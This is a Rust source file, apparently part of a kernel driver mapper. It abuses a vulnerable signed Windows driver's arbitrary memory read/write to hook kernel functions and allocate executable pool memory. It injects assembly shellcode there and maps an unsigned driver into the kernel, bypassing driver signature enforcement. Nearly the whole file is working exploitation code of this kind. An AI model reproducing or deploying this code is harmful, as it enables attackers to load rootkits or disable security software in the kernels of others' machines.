pub mod cr3;
pub mod module;
pub mod err;
pub mod hook;

use std::arch::global_asm;
use std::ffi::CString;
use std::io::Error;
use libloading::Library;
use peload_rs::backend::LoaderBackend;
use peload_rs::err::LdrError;
use peload_rs::execute::MfsRegister;
use peload_rs::hashbrown::HashMap;
use peload_rs::Ldr;
use peload_rs::memory::MemoryProtect;
use peload_rs::memory::module::ModuleLoaded;
use peload_rs::option::{GetExportMethod, LdrOption, UseLoadedModule};
use windows_sys::Win32::Foundation::FreeLibrary;
use windows_sys::Win32::System::LibraryLoader::{LoadLibraryExA, DONT_RESOLVE_DLL_REFERENCES, GetModuleFileNameA};
use winkernl_rs::sys::POOL_TYPE;
use x86_64::{PhysAddr, VirtAddr};
use crate::driver::DeviceDriver;
use crate::DriverMap;
use err::MapErr;
use module::get_all_modules;
use crate::mapper::module::{get_module_from_modules, SystemModule};

pub enum TypeOfRw {
    Physical,
    Virtual,
}

#[derive(Clone, Copy, PartialOrd, PartialEq, Eq, Ord)]
pub enum HookMode {
    OnExAllocPool,
    OnCustomHandler,
    OnFreePool,
}

#[derive(Clone)]
pub struct FuncHook {
    pub victim_func: VirtAddr,
    pub original_bytes: Vec<u8>,
    hook_mod:HookMode,
}

pub struct VulnDriverMap<'a, T: DriverMap> {
    name: String,
    driver: &'a DeviceDriver,
    mapper: T,
    loaded: Vec<SystemModule>,
    func_hook: Option<FuncHook>,
    ex_alloc_pool: VirtAddr,
    free_pool: VirtAddr,
    custom_handler: VirtAddr,
    _user32: Library,
    win32u: Library,
    cr3: Option<PhysAddr>
}

// pub struct AllocGuard<'a, T: DriverMap> {
//     vuln_driver: &'a mut VulnDriverMap<'a, T>,
//     base: VirtAddr,
// }
//
// impl<'a, T: DriverMap> AllocGuard<'a, T> {
//     fn write(&mut self, buf: &[u8]) -> Result<(), MapErr<T::E>> {
//         self.vuln_driver.vuln_write_memory(self.base, buf)
//     }
//
//     fn read(&mut self, buf: &mut [u8]) -> Result<(), MapErr<T::E>> {
//         self.vuln_driver.vuln_write_memory(self.base, buf)
//     }
// }
// impl<'a, T: DriverMap> Drop for AllocGuard<'a, T> {
//     fn drop(&mut self) {
//         self.vuln_driver.change_hook_mod_on_free_pool().unwrap_or_else(|_|panic!("failed to change hook mode"));
//     }
// }


fn nt_path_to_win32(path: &str) -> String {
    if let Some(rest) = path.strip_prefix(r"\SystemRoot") {
        return format!(r"{}{}", std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into()), rest);
    }
    if let Some(rest) = path.strip_prefix(r"\??\") {
        return rest.to_string();
    }
    path.to_string()
}



pub struct LdrDriver<'a, T: DriverMap> {
    ldr: Ldr<VulnDriverMap<'a, T>>,
}

impl<'a, T: DriverMap> LdrDriver<'a, T> {
    pub fn call_entry_point(&mut self) -> Result<i32, MapErr<T::E>> {
        let entry = self.ldr.entry_point();
        let ntstatus = self.ldr.mapper_mut().execute(entry, HashMap::new())?;
        Ok(ntstatus)
    }
}

impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    fn raw_read_memory(&mut self, addr: u64, buf: &mut [u8]) -> Result<(), T::E> {
        self.mapper.read_memory(self.driver, addr, buf)
    }

    fn raw_write_memory(&mut self, addr: u64, buf: &[u8]) -> Result<(), T::E> {
        self.mapper.write_memory(self.driver, addr, buf)
    }

    pub fn vuln_read_memory(&mut self, va: VirtAddr, buf: &mut [u8]) -> Result<(), MapErr<T::E>> {
        match self.cr3 {
            Some(cr3) => {
                let phys = self.drv_virtual_to_physical(cr3, va)?;
                self.raw_read_memory(phys.as_u64(), buf)
            }
            None => self.raw_read_memory(va.as_u64(), buf)
        }.map_err(MapErr::ReadError)
    }


    pub fn vuln_write_memory(&mut self, va: VirtAddr, buf: &[u8]) -> Result<(), MapErr<T::E>> {
        match self.cr3 {
            Some(cr3) => {
                let phys = self.drv_virtual_to_physical(cr3, va)?;
                self.raw_write_memory(phys.as_u64(), buf)
            }
            None => self.raw_write_memory(va.as_u64(), buf)
        }.map_err(MapErr::WriteError)
    }

    pub fn get_func_addr(&self, module: &str, module_path: &str, func_name: &str) -> Result<VirtAddr, MapErr<T::E>> {
        let module = get_module_from_modules(module, &self.loaded).map_err(MapErr::GetModule)?;
        let file = std::fs::read(module_path).map_err(MapErr::ReadFile)?;
        let pe = goblin::pe::PE::parse(&file).map_err(MapErr::ParsePe)?;
        let exported = pe.exports.iter().find(|e| e.name.map(|p| p == func_name).unwrap_or(false)).ok_or(MapErr::NotFindedExport(func_name.into()))?;
        Ok(VirtAddr::new(exported.rva as u64 + module.img_base))
    }

    pub fn init(&mut self) -> Result<(), MapErr<T::E>> {
        self.loaded = get_all_modules().map_err(MapErr::GetModule)?;
        let ex_alloc_pool = self.get_func_addr("ntoskrnl.exe", r"C:\Windows\System32\ntoskrnl.exe", "ExAllocatePool")?;
        let free_pool = self.get_func_addr("ntoskrnl.exe", r"C:\Windows\System32\ntoskrnl.exe", "ExFreePool")?;
        self.ex_alloc_pool = ex_alloc_pool;
        self.free_pool = free_pool;
        unsafe {
            println!("handler_size: {:#p}", handler_size as *const u8);
            let handler_size = handler_size() as usize;
            println!("handler_size: {}", handler_size);
            let mut handler_bytes = vec![0u8; handler_size];
            copy_handler(handler_bytes.as_mut_ptr());
            let custom_handler = VirtAddr::new(self.raw_allocate_pool(POOL_TYPE::NonPagedPoolExecute, handler_size)?);
            self.vuln_write_memory(custom_handler, &handler_bytes)?;
            self.custom_handler = custom_handler;
        }
        Ok(())
    }

    // pub fn allocate_pool(&mut self, pool_type: POOL_TYPE, num_bytes: usize) -> Result<AllocGuard<T>, MapErr<T::E>> {
    //     let base = VirtAddr::new(self.raw_allocate_pool(pool_type, num_bytes)?);
    //     Ok(AllocGuard {
    //         base, vuln_driver: self
    //     })
    // }

    pub fn new(mapper: T, name: String, driver: &'a DeviceDriver) -> Result<Self, MapErr<T::E>> where <T as DriverMap>::E: std::fmt::Debug {
        let user32 = unsafe {Library::new("user32.dll").map_err(MapErr::LoadModule)?};
        let win32u = unsafe {Library::new("win32u.dll").map_err(MapErr::LoadModule)?};
        let mut this = Self {
            name, driver, mapper,
            cr3: None, loaded: Vec::new(),
            func_hook: None,
            _user32: user32, win32u,
            ex_alloc_pool: VirtAddr::zero(),
            free_pool: VirtAddr::zero(),
            custom_handler: VirtAddr::zero(),
        };

        println!("Created new vuln driver35353");
        match T::TYPE_OF_RW {
            TypeOfRw::Virtual => {},
            TypeOfRw::Physical => {
                this.find_system_cr3_low_stub()?;
            }
        }
        println!("dfd");
        this.init()?;
       Ok(this)
    }

    pub fn get_loaded_modules(&self) -> Result<Vec<ModuleLoaded>, MapErr<T::E>> {
        Ok(self.loaded.iter().map(|m|ModuleLoaded::new(m.filename.clone(), nt_path_to_win32(&m.fullpath), m.img_base, m.size)).collect())
    }
    pub fn map_unsigned_driver(self, bytes: Vec<u8>) -> Result<LdrDriver<'a, T>, LdrError<MapErr<T::E>>> {
        let mut option = LdrOption::default();
        let fn_loaded_module = |this: &mut Self | this.get_loaded_modules();
        option.use_loaded_module = Some(UseLoadedModule::new(false, true, &fn_loaded_module, GetExportMethod::ParseExport));
        option.execute_tls_callback = false;
        option.erase_pe_header = false;
        option.load_module = None;
        let ldr = Ldr::new_from_static_bytes(self, bytes, None, None, &option)?;
        Ok(LdrDriver { ldr })
    }
}


global_asm!(include_str!("shellcode.asm"));

unsafe extern "C" {
    pub fn handler_size() -> usize;
    pub fn copy_handler(dst: *mut u8);
}

impl<'a, T: DriverMap> Drop for VulnDriverMap<'a, T> {
    fn drop(&mut self) {
        if !self.custom_handler.is_null() {
            self.free_pool(self.custom_handler.as_u64()).unwrap_or_else(|_|panic!("failed to free custom handler"));
        }
        if let Some(hook) = self.func_hook.take() {
            match self.vuln_write_memory(hook.victim_func, &hook.original_bytes) {
                Ok(()) => {},
                Err(_) => panic!("failed to write memory : {:#x} - {:#x?}", hook.victim_func, hook.original_bytes),
            }
        }
    }
}


impl<'a, T: DriverMap> LoaderBackend for VulnDriverMap<'a, T> {
    type E = MapErr<T::E>;
    fn read_memory(&mut self, addr: u64, buf: &mut [u8]) -> Result<(), Self::E> {
        self.vuln_read_memory(VirtAddr::new(addr), buf)
    }

    fn write_memory(&mut self, addr: u64, buf: &[u8]) -> Result<(), Self::E> {
        self.vuln_write_memory(VirtAddr::new(addr), buf)
    }

    fn alloc(&mut self, size: usize, protect: MemoryProtect) -> Result<u64, Self::E> {
        let pool_type = if protect.is_execute() {
            POOL_TYPE::NonPagedPoolExecute
        } else {
            POOL_TYPE::NonPagedPoolNx
        };
        self.raw_allocate_pool(pool_type, size)
    }

    fn free(&mut self, addr: u64, _size: usize) -> Result<(), Self::E> {
        self.free_pool(addr)
    }
    fn resolve_sys_path(&mut self, dll_name: &str) -> Result<String, Self::E> {
        let dll_name = CString::new(dll_name).unwrap();
        unsafe {
            let module = LoadLibraryExA(dll_name.as_ptr() as _, std::ptr::null_mut(), DONT_RESOLVE_DLL_REFERENCES);
            if module.is_null() {
                return Err(MapErr::LoadModuleRaw(Error::last_os_error()));
            }

            let mut buffer = vec![0u8; 260];
            let len = GetModuleFileNameA(module, buffer.as_mut_ptr(), buffer.len() as u32);
            let result = if len == 0 {
                Err(MapErr::GetFileName(Error::last_os_error()))
            } else {
                buffer.truncate(len as usize);
                Ok(String::from_utf8_lossy(&buffer).into_owned())
            };
            FreeLibrary(module);
            result
        }
    }

    fn read_file(&mut self, path: &str) -> Result<Vec<u8>, Self::E> {
        std::fs::read(path).map_err(MapErr::ReadFile)
    }

    fn execute(&mut self, addr: u64, _arg: HashMap<MfsRegister, u64>) -> Result<i32, Self::E> {
        self.call_custom_handler(addr)
    }
}